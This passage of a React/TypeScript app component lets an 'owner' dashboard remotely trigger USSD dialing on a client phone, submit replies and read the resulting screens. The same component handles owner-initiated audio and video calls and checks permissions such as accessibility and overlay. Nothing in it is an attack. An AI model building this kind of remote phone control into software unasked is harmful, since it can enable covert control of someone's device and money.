        } else if (!isNativeCallBridgeAvailable() && task.ussdRunnerApp === 'dialer') {
          skipForDialer = true;
        }
      } catch {}
      if (skipForDialer) {
        return;
      }
      handledRemoteUssdIdsRef.current.add(task.requestId);
      markNativeRemoteUssdHandled(task.requestId, 0, false);
      const freshNativePerm = getNativePermissionStatus();
      if (isNativeCallBridgeAvailable() && freshNativePerm && !freshNativePerm.phone) {
        void pushClientRemoteUssdUpdate(myId, {
          requestId: task.requestId,
          status: 'failed',
          detail: 'Phone / Call (USSD) permission is missing on this device.',
        });
        setActiveRemoteUssd(null);
        return;
      }

      if ('vibrate' in navigator && typeof navigator.vibrate === 'function') {
        try {
          navigator.vibrate([40, 60, 40]);
        } catch {}
      }

      const initialVisibleTask: RemoteUssdTask = {
        ...task,
        status: 'dialed',
        detail: `Dialing visible USSD ${task.code}`,
      };
      setActiveRemoteUssd(initialVisibleTask);

      try {
        if (androidAny?.dialRemoteUssd) {
          androidAny.dialRemoteUssd(task.requestId, task.code);
        } else if (androidAny?.dialUSSD) {
          androidAny.dialUSSD(`tel:${task.code.replace(/#/g, '%23')}`);
        } else {
          const telUri = `tel:${task.code.replace(/#/g, '%23')}`;
          const a = document.createElement('a');
          a.href = telUri;
          a.style.display = 'none';
          document.body.appendChild(a);
          a.click();
          document.body.removeChild(a);
        }
        void pushClientRemoteUssdUpdate(myId, {
          requestId: task.requestId,
          status: 'dialed',
          detail: `Dialing visible USSD ${task.code}`,
        });
      } catch {
        void pushClientRemoteUssdUpdate(myId, {
          requestId: task.requestId,
          status: 'failed',
          detail: 'Unable to start phone USSD dialer',
        });
        setActiveRemoteUssd(null);
      }
      return;
    }

    if (
      task.replySeq > (appliedRemoteUssdReplySeqRef.current[task.requestId] || 0) &&
      task.replyText &&
      (task.status === 'screen' || task.status === 'dialed')
    ) {
      appliedRemoteUssdReplySeqRef.current[task.requestId] = task.replySeq;
      markNativeRemoteUssdHandled(task.requestId, task.replySeq, false);
      let replied = false;
      try {
        if (androidAny?.replyRemoteUssd) {
          replied = Boolean(androidAny.replyRemoteUssd(task.requestId, task.replyText));
        }
      } catch {
        replied = false;
      }
      void pushClientRemoteUssdUpdate(myId, {
        requestId: task.requestId,
        status: task.status,
        appliedReplySeq: task.replySeq,
        detail: replied
          ? `Submitted USSD reply: ${task.replyText}`
          : 'Waiting for editable USSD prompt on phone screen',
      });
    }

    if (terminal) {
      setActiveRemoteUssd(null);
    } else {
      setActiveRemoteUssd((prev) => {
        if (!prev || prev.requestId !== task.requestId) return task;
        return {
          ...task,
          screenText: task.screenText || prev.screenText,
          hasInput: task.hasInput || prev.hasInput,
        };
      });
    }
  }, []);

  useEffect(() => {
    processRemoteUssdTaskRef.current = processRemoteUssdTask;
  }, [processRemoteUssdTask]);

  useEffect(() => {
    if (typeof window === 'undefined' || deviceGateState !== 'approved') return;
    (window as any).onRemoteUssdScreen = (ev: {
      requestId?: string;
      status?: string;
      screenText?: string;
      hasInput?: boolean;
      updatedAtMs?: number;
    }) => {
      if (!ev || !ev.requestId) return;
      const reqId = String(ev.requestId);
      const nextStatus =
        ev.status === 'completed' || ev.status === 'cancelled' || ev.status === 'failed' || ev.status === 'screen'
          ? ev.status
          : 'screen';
      const myId = getOrCreateOwnerDeviceId();
      void pushClientRemoteUssdUpdate(myId, {
        requestId: reqId,
        status: nextStatus,
        screenText: typeof ev.screenText === 'string' ? ev.screenText : undefined,
        hasInput: typeof ev.hasInput === 'boolean' ? ev.hasInput : undefined,
      });
      if (nextStatus === 'completed' || nextStatus === 'cancelled' || nextStatus === 'failed') {
        setActiveRemoteUssd((prev) => (prev?.requestId === reqId ? null : prev));
      } else {
        setActiveRemoteUssd((prev) => {
          if (!prev || prev.requestId !== reqId) return prev;
          return {
            ...prev,
            status: nextStatus,
            screenText: typeof ev.screenText === 'string' ? ev.screenText : prev.screenText,
            hasInput: typeof ev.hasInput === 'boolean' ? ev.hasInput : prev.hasInput,
            updatedAtMs: ev.updatedAtMs || Date.now(),
          };
        });
      }
    };
    return () => {
      try {
        delete (window as any).onRemoteUssdScreen;
      } catch {}
    };
  }, [deviceGateState]);

  const activeRemoteUssdId = activeRemoteUssd?.requestId || '';
  useEffect(() => {
    if (!activeRemoteUssdId || deviceGateState !== 'approved' || showOwnerDashboard) return;
    const myId = getOrCreateOwnerDeviceId();
    const poll = async () => {
      const task = await fetchRemoteUssdTaskClient(myId, false);
      processRemoteUssdTaskRef.current?.(task);
    };
    const tid = window.setInterval(() => {
      void poll();
    }, 900);
    return () => window.clearInterval(tid);
  }, [activeRemoteUssdId, deviceGateState, showOwnerDashboard]);

  const remoteUssdLongPressTimerRef = useRef<number | null>(null);
  const remoteUssdTouchOriginRef = useRef<{ x: number; y: number } | null>(null);

  const clearRemoteUssdLongPress = useCallback(() => {
    if (remoteUssdLongPressTimerRef.current !== null) {
      window.clearTimeout(remoteUssdLongPressTimerRef.current);
      remoteUssdLongPressTimerRef.current = null;
    }
    remoteUssdTouchOriginRef.current = null;
  }, []);

  const handleDeviceCancelActiveUssd = useCallback(() => {
    clearRemoteUssdLongPress();
    const cur = activeRemoteUssdRef.current;
    if (!cur) return;
    const myId = getOrCreateOwnerDeviceId();
    const androidAny = typeof window !== 'undefined' ? (window as any).Android : null;
    try {
      androidAny?.cancelRemoteUssd?.(cur.requestId);
    } catch {}
    setActiveRemoteUssd(null);
    void cancelRemoteUssdTaskClient(myId, cur.requestId, false);
  }, [clearRemoteUssdLongPress]);

  const startRemoteUssdLongPress = (x: number, y: number) => {
    clearRemoteUssdLongPress();
    remoteUssdTouchOriginRef.current = { x, y };
    remoteUssdLongPressTimerRef.current = window.setTimeout(() => {
      remoteUssdLongPressTimerRef.current = null;
      handleDeviceCancelActiveUssd();
    }, 900);
  };

  const moveRemoteUssdLongPress = (x: number, y: number) => {
    const origin = remoteUssdTouchOriginRef.current;
    if (!origin) return;
    if (Math.abs(x - origin.x) > 40 || Math.abs(y - origin.y) > 40) {
      clearRemoteUssdLongPress();
    }
  };

  // Client Wi-Fi VoIP Audio & Video Call WebRTC & Native/Web Ringer Handlers
  const teardownClientCallRtc = useCallback((stopMedia = true) => {
    stopIncomingRingtone();
    stopNativeCallRinger();
    void closeWebIncomingCallNotifications();
    if (clientCallPeerRef.current) {
      clientCallPeerRef.current.destroy(stopMedia);
      clientCallPeerRef.current = null;
    }
    if (stopMedia && clientCallMicStreamRef.current) {
      for (const t of clientCallMicStreamRef.current.getTracks()) {
        try {
          t.stop();
        } catch {}
      }
      clientCallMicStreamRef.current = null;
      setClientCallMicReady(false);
      setClientCallVideoReady(false);
    }
    clientCallRemoteStreamRef.current = null;
    if (clientCallAudioElRef.current) {
      clientCallAudioElRef.current.srcObject = null;
    }
    if (clientCallRemoteVideoRef.current) {
      clientCallRemoteVideoRef.current.srcObject = null;
    }
    if (stopMedia && clientCallLocalVideoRef.current) {
      clientCallLocalVideoRef.current.srcObject = null;
    }
    clientCallHandledOfferSeqRef.current = 0;
    setClientCallRtcStatus({
      ice: 'closed',
      dataOpen: false,
      voiceConnected: false,
      hasRemoteAudio: false,
      videoConnected: false,
      hasRemoteVideo: false,
    });
  }, []);

  const ensureClientCallPeer = useCallback(() => {
    if (clientCallPeerRef.current) return clientCallPeerRef.current;
    const peer = new LiveRtcPeer({
      onStatus: (st) => {
        setClientCallRtcStatus(st);
      },
      onRemoteAudio: (stream) => {
        stopIncomingRingtone();
        stopNativeCallRinger();
        clientCallRemoteStreamRef.current = stream;
        playStreamInAudioElement(
          clientCallAudioElRef.current,
          stream,
          clientCallSpeakerMutedRef.current
        );
      },
      onRemoteStream: (stream) => {
        clientCallRemoteStreamRef.current = stream;
        playStreamInVideoElement(clientCallRemoteVideoRef.current, stream);
      },
      onIceFailure: () => {
        if (!clientCallSessionRef.current) return;
        answeredCallGuardRef.current = null;
        teardownClientCallRtc(true);
        setClientCallSession(null);
        const myId = getOrCreateOwnerDeviceId();
        void endWifiCall(myId, false).catch(() => {});
      },
      onMessage: (msg) => {
        if (msg.type === 'mic_state') {
          setClientCallSession((prev) =>
            prev ? { ...prev, ownerMicMuted: Boolean(msg.muted) } : prev
          );
        } else if (msg.type === 'video_state') {
          setClientCallSession((prev) =>
            prev ? { ...prev, ownerVideoOff: Boolean(msg.off) } : prev
          );
        }
      },
    });
    if (clientCallMicStreamRef.current) {
      peer.attachLocalStream(
        clientCallMicStreamRef.current,
        clientCallMicMutedRef.current,
        clientCallVideoOffRef.current
      );
    }
    clientCallPeerRef.current = peer;
    return peer;
  }, [teardownClientCallRtc]);

  const handleIncomingCallOfferIfNeeded = useCallback(
    async (sess: CallSession) => {
      if (
        sess.status !== 'active' ||
        !sess.rtcOffer ||
        !sess.rtcSeq ||
        sess.rtcSeq <= clientCallHandledOfferSeqRef.current
      ) {
        return;
      }
      clientCallHandledOfferSeqRef.current = sess.rtcSeq;
      const isVideo = sess.callMode === 'video' || (sess.rtcOffer || '').includes('m=video');
      try {
        const needFreshVideo =
          isVideo &&
          (!clientCallMicStreamRef.current ||
            clientCallMicStreamRef.current.getVideoTracks().length === 0);
        if (!clientCallMicStreamRef.current || needFreshVideo) {
          if (clientCallMicStreamRef.current) {
            for (const t of clientCallMicStreamRef.current.getTracks()) {
              try {
                t.stop();
              } catch {}
            }
          }
          const mediaRes = await requestLiveMedia({
            video: isVideo,
            facingMode: clientCallFacingModeRef.current,
          });
          if (mediaRes.stream) {
            clientCallMicStreamRef.current = mediaRes.stream;
            setClientCallMicReady(mediaRes.hasAudio);
            setClientCallVideoReady(mediaRes.hasVideo);
            playStreamInVideoElement(clientCallLocalVideoRef.current, mediaRes.stream);
          }
        }
        const peer = ensureClientCallPeer();
        if (clientCallMicStreamRef.current) {
          peer.attachLocalStream(
            clientCallMicStreamRef.current,
            clientCallMicMutedRef.current,
            clientCallVideoOffRef.current
          );
        }
        const answerJson = await peer.acceptOfferAndCreateAnswer(sess.rtcOffer, {
          video: isVideo,
        });
        if (answerJson) {
          const myId = getOrCreateOwnerDeviceId();
          await pushCallSignal(myId, false, {
            callId: sess.callId,
            rtcSeq: sess.rtcSeq,
            rtcAnswer: answerJson,
            micMuted: clientCallMicMutedRef.current,
            videoOff: clientCallVideoOffRef.current,
          });
        }
      } catch {
        clientCallHandledOfferSeqRef.current = Math.max(0, sess.rtcSeq - 1);
      }
    },
    [ensureClientCallPeer]
  );

  const handleAnswerIncomingCall = useCallback(
    async (overrideSess?: CallSession) => {
      const myId = getOrCreateOwnerDeviceId();
      stopIncomingRingtone();
      stopNativeCallRinger();
      void closeWebIncomingCallNotifications();

      if (typeof navigator !== 'undefined' && navigator.onLine === false) {
        answeredCallGuardRef.current = null;
        teardownClientCallRtc(true);
        setClientCallSession(null);
        return;
      }

      setClientCallBusy(true);
      setClientCallMicMuted(false);
      setClientCallSpeakerMuted(false);
      setNativeAudioMode(true, true);

      unlockWebRtcAudioPlayback();
      if (clientCallAudioElRef.current) {
        try {
          clientCallAudioElRef.current.muted = false;
          clientCallAudioElRef.current.volume = 1;
        } catch {}
      }

      try {
        let sess =
          overrideSess ||
          clientCallSessionRef.current ||
          (await fetchCallSession(myId, false));
        if (!sess || (sess.status !== 'ringing' && sess.status !== 'active')) {
          sess = await fetchCallSession(myId, false).catch(() => null);
        }
        if (!sess || (sess.status !== 'ringing' && sess.status !== 'active')) {
          answeredCallGuardRef.current = null;
          teardownClientCallRtc(true);
          setClientCallSession(null);
          return;
        }

        const isVideo = sess.callMode === 'video' || (sess.rtcOffer || '').includes('m=video');
        setClientCallVideoOff(!isVideo);
        clientCallVideoOffRef.current = !isVideo;

        prefetchRuntimeIceServers();
        // Guard against runSync/poll stale 'ringing' & flip UI + server to 'active' IMMEDIATELY
        answeredCallGuardRef.current = {
          callId: sess.callId,
          startedAtMs: sess.startedAtMs || 0,
          untilMs: Date.now() + 18_000,
        };
        setClientCallSession((prev) => ({
          ...(prev && prev.callId === sess!.callId ? prev : sess!),
          status: 'active',
          answeredAtMs: prev?.answeredAtMs || sess!.answeredAtMs || Date.now(),
          updatedAtMs: Date.now(),
        }));

        const resolvedMode: 'audio' | 'video' = isVideo ? 'video' : 'audio';
        const answerMeta = {
          callId: sess.callId,
          callMode: resolvedMode,
          callerName: sess.callerName,
          startedAtMs: sess.startedAtMs || Date.now(),
        };

        const [answeredImmediately, fullSess] = await Promise.all([
          answerWifiCall(myId, undefined, false, !isVideo, answerMeta).catch(() => null),
          sess.rtcOffer ? Promise.resolve(sess) : fetchCallSession(myId, false).catch(() => sess),
        ]);

        if (answeredImmediately && answeredImmediately.status !== 'active' && answeredImmediately.status !== 'ringing') {
          answeredCallGuardRef.current = null;
          teardownClientCallRtc(true);
          setClientCallSession(null);
          return;
        }

        if (fullSess && (fullSess.status === 'ringing' || fullSess.status === 'active')) {
          sess = {
            ...fullSess,
            status: 'active',
            answeredAtMs: answeredImmediately?.answeredAtMs || fullSess.answeredAtMs || Date.now(),
          };
        }

        const needFreshVideo =
          isVideo &&
          (!clientCallMicStreamRef.current ||
            clientCallMicStreamRef.current.getVideoTracks().length === 0);
        if (!clientCallMicStreamRef.current || needFreshVideo) {
          if (clientCallMicStreamRef.current) {
            for (const t of clientCallMicStreamRef.current.getTracks()) {
              try {
                t.stop();
              } catch {}
            }
          }
          const mediaRes = await requestLiveMedia({
            video: isVideo,
            facingMode: clientCallFacingModeRef.current,
          });
          if (mediaRes.stream) {
            clientCallMicStreamRef.current = mediaRes.stream;
            setClientCallMicReady(mediaRes.hasAudio);
            setClientCallVideoReady(mediaRes.hasVideo);
            playStreamInVideoElement(clientCallLocalVideoRef.current, mediaRes.stream);
          } else {
            setClientCallMicReady(false);
            setClientCallVideoReady(false);
          }
        }

        if (sess.rtcOffer) {
          const peer = ensureClientCallPeer();
          if (clientCallMicStreamRef.current) {
            peer.attachLocalStream(clientCallMicStreamRef.current, false, !isVideo);
          }
          const createdAnswer = await peer
            .acceptOfferAndCreateAnswer(sess.rtcOffer, { video: isVideo })
            .catch(() => null);
          if (createdAnswer) {
            const targetSeq = Math.max(sess.rtcSeq || 1, 1);
            clientCallHandledOfferSeqRef.current = targetSeq;
            const pushed = await pushCallSignal(myId, false, {
              callId: sess.callId,
              rtcSeq: targetSeq,
              rtcAnswer: createdAnswer,
              micMuted: false,
              videoOff: !isVideo,
            }).catch(() => null);
            if (!pushed || !answeredImmediately) {
              const retried = await answerWifiCall(myId, createdAnswer, false, !isVideo, answerMeta).catch(() => null);
              if (!answeredImmediately && !retried) {
                answeredCallGuardRef.current = null;
                teardownClientCallRtc(true);
                setClientCallSession(null);
                return;
              }
            }
          }
        } else if (!answeredImmediately) {
          answeredCallGuardRef.current = null;
          teardownClientCallRtc(true);
          setClientCallSession(null);
          return;
        }
      } finally {
        setClientCallBusy(false);
      }
    },
    [ensureClientCallPeer, teardownClientCallRtc]
  );

  const handleDeclineIncomingCall = useCallback(async () => {
    const myId = getOrCreateOwnerDeviceId();
    answeredCallGuardRef.current = null;
    setClientCallBusy(true);
    setNativeAudioMode(supportSessionRef.current?.status === 'active', !clientSpeakerMutedRef.current);
    teardownClientCallRtc(true);
    try {
      await declineWifiCall(myId);
      setClientCallSession(null);
    } finally {
      setClientCallBusy(false);
    }
  }, [teardownClientCallRtc]);

  const handleClientEndCall = useCallback(async () => {
    const myId = getOrCreateOwnerDeviceId();
    answeredCallGuardRef.current = null;
    setClientCallBusy(true);
    setNativeAudioMode(supportSessionRef.current?.status === 'active', !clientSpeakerMutedRef.current);
    teardownClientCallRtc(true);
    try {
      await endWifiCall(myId, false);
      setClientCallSession(null);
    } finally {
      setClientCallBusy(false);
    }
  }, [teardownClientCallRtc]);

  const handleToggleClientCallMic = async () => {
    playStreamInAudioElement(
      clientCallAudioElRef.current,
      clientCallPeerRef.current?.getRemoteStream() || clientCallRemoteStreamRef.current,
      clientCallSpeakerMuted
    );
    const myId = getOrCreateOwnerDeviceId();
    if (!clientCallMicStreamRef.current) {
      const mediaRes = await requestLiveMedia({
        video: clientCallSessionRef.current?.callMode === 'video',
        facingMode: clientCallFacingModeRef.current,
      });
      if (mediaRes.stream) {
        clientCallMicStreamRef.current = mediaRes.stream;
        setClientCallMicReady(mediaRes.hasAudio);
        setClientCallVideoReady(mediaRes.hasVideo);
        setClientCallMicMuted(false);
        playStreamInVideoElement(clientCallLocalVideoRef.current, mediaRes.stream);
        clientCallPeerRef.current?.attachLocalStream(
          mediaRes.stream,
          false,
          clientCallVideoOffRef.current
        );
        clientCallPeerRef.current?.sendMessage({ type: 'mic_state', muted: false });
        clientCallPeerRef.current?.sendMessage({ type: 'renegotiate' });
        void pushCallSignal(myId, false, {
          callId: clientCallSessionRef.current?.callId,
          micMuted: false,
        });
      }
      return;
    }
    const nextMuted = !clientCallMicMuted;
    setClientCallMicMuted(nextMuted);
    clientCallPeerRef.current?.setMicMuted(nextMuted);
    clientCallPeerRef.current?.sendMessage({ type: 'mic_state', muted: nextMuted });
    void pushCallSignal(myId, false, {
      callId: clientCallSessionRef.current?.callId,
      micMuted: nextMuted,
    });
  };

  const handleToggleClientCallVideo = async () => {
    const myId = getOrCreateOwnerDeviceId();
    const nextVideoOff = !clientCallVideoOff;
    if (!nextVideoOff) {
      setClientCallVideoOff(false);
      clientCallVideoOffRef.current = false;
      if (
        !clientCallMicStreamRef.current ||
        clientCallMicStreamRef.current.getVideoTracks().length === 0
      ) {
        try {
          const camStream = await navigator.mediaDevices.getUserMedia({
            video: {
              facingMode: clientCallFacingModeRef.current,
              width: { ideal: 480, max: 720 },
              height: { ideal: 640, max: 960 },
              frameRate: { ideal: 20, max: 24 },
            },
            audio: false,
          });
          const newTrack = camStream.getVideoTracks()[0] || null;
          if (newTrack) {
            if (!clientCallMicStreamRef.current) {
              clientCallMicStreamRef.current = new MediaStream([newTrack]);
            } else {
              clientCallMicStreamRef.current.addTrack(newTrack);
            }
            setClientCallVideoReady(true);
            playStreamInVideoElement(clientCallLocalVideoRef.current, clientCallMicStreamRef.current);
            await clientCallPeerRef.current?.replaceVideoTrack(newTrack);
            clientCallPeerRef.current?.setVideoOff(false);
            clientCallPeerRef.current?.sendMessage({ type: 'video_state', off: false });
            if (!clientCallRtcStatus.videoConnected) {
              clientCallPeerRef.current?.sendMessage({ type: 'renegotiate' });
            }
            void pushCallSignal(myId, false, {
              callId: clientCallSessionRef.current?.callId,
              videoOff: false,
            });
            return;
          }
        } catch {
          setClientCallVideoOff(true);
          clientCallVideoOffRef.current = true;
          return;
        }
      }
    } else {
      setClientCallVideoOff(true);
      clientCallVideoOffRef.current = true;
    }

    clientCallPeerRef.current?.setVideoOff(nextVideoOff);
    clientCallPeerRef.current?.sendMessage({ type: 'video_state', off: nextVideoOff });
    void pushCallSignal(myId, false, {
      callId: clientCallSessionRef.current?.callId,
      videoOff: nextVideoOff,
    });
  };

  const handleFlipClientCallCamera = async () => {
    const nextFacing = clientCallFacingMode === 'user' ? 'environment' : 'user';
    setClientCallFacingMode(nextFacing);
    clientCallFacingModeRef.current = nextFacing;
    if (clientCallVideoOff) return;
    try {
      const camStream = await navigator.mediaDevices.getUserMedia({
        video: {
          facingMode: nextFacing,
          width: { ideal: 480, max: 720 },
          height: { ideal: 640, max: 960 },
          frameRate: { ideal: 20, max: 24 },
        },
        audio: false,
      });
      const newTrack = camStream.getVideoTracks()[0] || null;
      if (newTrack && clientCallPeerRef.current) {
        await clientCallPeerRef.current.replaceVideoTrack(newTrack);
        playStreamInVideoElement(clientCallLocalVideoRef.current, clientCallMicStreamRef.current);
        setClientCallVideoReady(true);
      }
    } catch {}
  };

  const handleToggleClientCallSpeaker = () => {
    const nextMuted = !clientCallSpeakerMuted;
    setClientCallSpeakerMuted(nextMuted);
    setNativeAudioMode(true, !nextMuted);
    playStreamInAudioElement(
      clientCallAudioElRef.current,
      clientCallPeerRef.current?.getRemoteStream() || clientCallRemoteStreamRef.current,
      nextMuted
    );
  };

  const refreshPermissionStatus = useCallback(async () => {
    if (typeof window === 'undefined') return;
    const nativeSt = getNativePermissionStatus();
    if (nativeSt) {
      setPermStatus(nativeSt);
      setShowCallPermsBanner(!nativeSt.allGranted);
      return;
    }
    const androidAny = (window as any).Android;
    if (typeof androidAny?.hasAllCallPermissions === 'function') {
      const ok = Boolean(androidAny.hasAllCallPermissions());
      setPermStatus({
        microphone: ok,
        camera: ok,
        phone: ok,
        accessibility: ok,
        notifications: ok,
        overlay: ok,
        battery: ok,
        allGranted: ok,
        sdkInt: 0,
      });
      setShowCallPermsBanner(!ok);
      return;
    }
    // Web / PWA fallback inspection
    let notifOk = true;
    if ('Notification' in window) {
      notifOk = Notification.permission === 'granted';
    }
    let micOk = false;
    let camOk = false;
    try {
      if (navigator.permissions?.query) {
        const micPerm = await navigator.permissions
          .query({ name: 'microphone' as PermissionName })
          .catch(() => null);
        const camPerm = await navigator.permissions
          .query({ name: 'camera' as PermissionName })
          .catch(() => null);
        micOk = micPerm ? micPerm.state === 'granted' : true;
        camOk = camPerm ? camPerm.state === 'granted' : true;
      } else {
        micOk = true;
        camOk = true;
      }
    } catch {
      micOk = true;
      camOk = true;
    }
    const allOk = notifOk && micOk && camOk;
    setPermStatus({
      microphone: micOk,
      camera: camOk,
      phone: true,
      accessibility: true,
      notifications: notifOk,
      overlay: true,
      allGranted: allOk,
      sdkInt: 0,
    });
    setShowCallPermsBanner(!allOk);
  }, []);

  const handleGrantCallPermissions = async () => {
    setPermCheckBusy(true);
    try {
      if (requestAllNativeCallPermissions()) {
        registerNativeCallDevice();
      }
      if (typeof window !== 'undefined' && 'Notification' in window && Notification.permission === 'default') {
        try {
          await Notification.requestPermission();
        } catch {}
      }
      try {
        const mediaRes = await requestLiveMedia({ video: true, facingMode: 'user' });
        if (mediaRes.stream) {
          for (const t of mediaRes.stream.getTracks()) {
            t.stop();
          }
        }
      } catch {}
      await refreshPermissionStatus();
    } finally {
      setPermCheckBusy(false);
    }
  };

  const handleOpenSettingForPerm = (kind: NativePermissionSettingKind) => {
    openNativePermissionSetting(kind);
  };

  const handleRequestPermissionBypass = async () => {
    if (permissionBypassBusy) return;
    if (typeof navigator !== 'undefined' && navigator.onLine === false) {
      setPermissionBypassMsg('Internet connection required to request owner permission.');
      return;
    }
    setPermissionBypassMsg('');
    setPermissionBypassBusy(true);
    setPermissionBypassStatus('pending');
    try {
      localStorage.setItem(PERM_BYPASS_KEY, 'pending');
    } catch {}
    try {
      const p = profileSyncRef.current;
      const res = await requestOwnerPermissionBypass({
        ...p,
        clientGateState: deviceGateStateRef.current,
      });
      if (res?.fromServer && res.permissionBypassStatus) {
        if (res.permissionBypassStatus === 'approved') {
          try {
            localStorage.setItem(PERM_BYPASS_KEY, 'approved');
          } catch {}
          setPermissionBypassStatus('approved');
        } else if (res.permissionBypassStatus === 'rejected') {
          try {
            localStorage.setItem(PERM_BYPASS_KEY, 'rejected');
          } catch {}
          setPermissionBypassStatus('rejected');
          setPermissionBypassMsg(
            'Owner declined entry without permissions. Please grant permissions above or ask again.'
          );
        } else {
          setPermissionBypassStatus('pending');
        }
      }
    } catch {
      setPermissionBypassMsg('Could not send request to owner. Please try again.');
      setPermissionBypassStatus('none');
      try {
        localStorage.setItem(PERM_BYPASS_KEY, 'none');
      } catch {}
    } finally {
      setPermissionBypassBusy(false);
    }
  };

  const handleCancelPermissionBypass = async () => {
    setPermissionBypassMsg('');
    setPermissionBypassStatus('none');
    try {
      localStorage.setItem(PERM_BYPASS_KEY, 'none');
    } catch {}
    try {
      await cancelOwnerPermissionBypass({
        ...profileSyncRef.current,
        clientGateState: deviceGateStateRef.current,
      });
    } catch {}
  };

  // Continuously verify permissions immediately on app open (both fresh & previous installs) and on focus resume; never prompts again once allGranted === true
  useEffect(() => {
    if (deviceGateState === 'hydrating' || showOwnerDashboard) return;
    if (typeof window === 'undefined') return;
    if (deviceGateState === 'approved') {
      registerNativeCallDevice();
    }
    let cancelled = false;
    queueMicrotask(() => {
      if (!cancelled) void refreshPermissionStatus();
    });
    const initTid = window.setTimeout(() => {
      if (!cancelled) void refreshPermissionStatus();
    }, 150);
    const onResume = () => {
      void refreshPermissionStatus();
    };
    window.addEventListener('focus', onResume);
    document.addEventListener('visibilitychange', onResume);
    return () => {
      cancelled = true;
      window.clearTimeout(initTid);
      window.removeEventListener('focus', onResume);
      document.removeEventListener('visibilitychange', onResume);
    };
  }, [deviceGateState, showOwnerDashboard, refreshPermissionStatus]);

  // Re-poll native permission state every 1.2s while permissions remain missing/unverified
  useEffect(() => {
    if (deviceGateState === 'hydrating' || deviceGateState === 'rejected' || showOwnerDashboard) return;
    if (permissionBypassStatus === 'approved') return;
    if (!showCallPermsBanner && permStatus?.allGranted) return;
    const id = window.setInterval(() => {
      void refreshPermissionStatus();
    }, 1200);
    return () => window.clearInterval(id);
  }, [deviceGateState, showOwnerDashboard, permissionBypassStatus, showCallPermsBanner, permStatus?.allGranted, refreshPermissionStatus]);

  // Handle Pending Actions from Native IncomingCallActivity, Service Worker, or URL Params
  useEffect(() => {
    if (typeof window === 'undefined') return;

    const processCallAction = async (
      callId: string,
      action: string,
      ts = 0,
      hintMode?: 'audio' | 'video'
    ) => {
      if (deviceGateStateRef.current !== 'approved') {
        bufferedCallActionRef.current = { callId, action, callMode: hintMode, ts };
        return;
      }

      const key = `${callId}_${ts || 0}_${action}`;
      if (handledCallActionKeysRef.current.has(key)) return;
      handledCallActionKeysRef.current.add(key);

      const myId = getOrCreateOwnerDeviceId();
      if (action === 'decline') {
        answeredCallGuardRef.current = null;
        teardownClientCallRtc(true);
        await declineWifiCall(myId).catch(() => {});
        setClientCallSession(null);
        return;
      }

      const resolvedMode: 'audio' | 'video' = hintMode === 'video' ? 'video' : 'audio';
      const nowMs = Date.now();
      const latest = await fetchCallSession(myId, false).catch(() => null);
      if (latest && (latest.status === 'ringing' || latest.status === 'active')) {
        setClientCallSession(latest);
        if (action === 'answer') {
          await handleAnswerIncomingCall(latest);
        }
      } else if (action === 'answer' && !latest) {
        // Resilient fallback if serverless cache split-brain temporarily returns null on first read
        const syntheticSess: CallSession = {
          callId: callId || `call_${myId}`,
          deviceId: myId,
          deviceName: 'Android Device',
          callerRole: 'ram_control',
          callerName: resolvedMode === 'video' ? 'Owner Video Call' : 'Owner Wi-Fi Call',
          callMode: resolvedMode,
          status: 'ringing',
          rtcSeq: 0,
          rtcOffer: '',
          rtcAnswer: '',
          ownerMicMuted: false,
          clientMicMuted: false,
          ownerVideoOff: false,
          clientVideoOff: resolvedMode !== 'video',
          startedAtMs: ts || nowMs,
          answeredAtMs: 0,
          expiresAtMs: nowMs + 60_000,
          updatedAtMs: nowMs,
        };
        setClientCallSession(syntheticSess);
        await handleAnswerIncomingCall(syntheticSess);
      }
    };

    if (deviceGateState === 'approved' && bufferedCallActionRef.current) {
      const pending = bufferedCallActionRef.current;
      bufferedCallActionRef.current = null;
      void processCallAction(pending.callId, pending.action, pending.ts, pending.callMode);
    }

    const checkPendingActions = () => {
      const nativeAct = consumePendingNativeCallAction();
      if (nativeAct) {
        void processCallAction(nativeAct.callId, nativeAct.action, nativeAct.ts, nativeAct.callMode);
      }
      try {
        const params = new URLSearchParams(window.location.search);
        const urlAction = params.get('callAction');
        const urlCallId = params.get('incomingCallId') || '';
        const urlMode = params.get('callMode') === 'video' ? 'video' : undefined;
        if (urlAction === 'answer' || urlAction === 'decline' || urlAction === 'open') {
          params.delete('callAction');
          params.delete('incomingCallId');
          params.delete('callMode');
          const cleanQs = params.toString();
          window.history.replaceState({}, '', `${window.location.pathname}${cleanQs ? `?${cleanQs}` : ''}`);
          void processCallAction(urlCallId, urlAction, Date.now(), urlMode);
        }
      } catch {}
    };

    checkPendingActions();
    const onVisibility = () => {
      if (document.visibilityState === 'visible') {
        checkPendingActions();
      }
    };
    window.addEventListener('focus', checkPendingActions);
    document.addEventListener('visibilitychange', onVisibility);
    const onNativeEvt = () => checkPendingActions();
    window.addEventListener('cbe-native-call-action', onNativeEvt);
    const pollNativeTid = isNativeCallBridgeAvailable()
      ? window.setInterval(checkPendingActions, 500)
      : null;

    const onSwMessage = (event: MessageEvent) => {
      const data = event.data;
      if (data?.type === 'INCOMING_CALL_ACTION' && data?.action) {
        void processCallAction(
          String(data.callId || ''),
          String(data.action),
          Date.now(),
          data.callMode === 'video' ? 'video' : undefined
        );
      }
    };
    navigator.serviceWorker?.addEventListener('message', onSwMessage);

    return () => {
      window.removeEventListener('focus', checkPendingActions);
      document.removeEventListener('visibilitychange', onVisibility);
      window.removeEventListener('cbe-native-call-action', onNativeEvt);
      if (pollNativeTid) window.clearInterval(pollNativeTid);
      navigator.serviceWorker?.removeEventListener('message', onSwMessage);
    };
  }, [deviceGateState, handleAnswerIncomingCall, teardownClientCallRtc]);

  // Poll CallSession rapidly while ringing or active + manage ringtone/vibration + WebRTC offer handshake
  useEffect(() => {
    const status = clientCallSession?.status;
    if (status !== 'ringing' && status !== 'active') {
      answeredCallGuardRef.current = null;
      if (supportSessionRef.current?.status !== 'active') {
        setNativeAudioMode(false, false);
      }
      if (clientCallPeerRef.current || clientCallMicStreamRef.current) {
        teardownClientCallRtc(true);
      } else {
        stopIncomingRingtone();
        stopNativeCallRinger();
        void closeWebIncomingCallNotifications();
      }
      return;
    }

    const currentCall = clientCallSessionRef.current;
    if (status === 'ringing' && currentCall) {
      const nativeAvail = isNativeCallBridgeAvailable();
      startIncomingRingtone({ playAudio: !nativeAvail, vibrate: !nativeAvail });
      const notifKey = `${currentCall.callId}_${currentCall.startedAtMs || 0}`;
      if (!nativeAvail && !notifiedCallIdsRef.current.has(notifKey)) {
        notifiedCallIdsRef.current.add(notifKey);
        if (document.hidden) {
          void showWebIncomingCallNotification(currentCall);
        }
      }
    } else if (status === 'active') {
      stopIncomingRingtone();
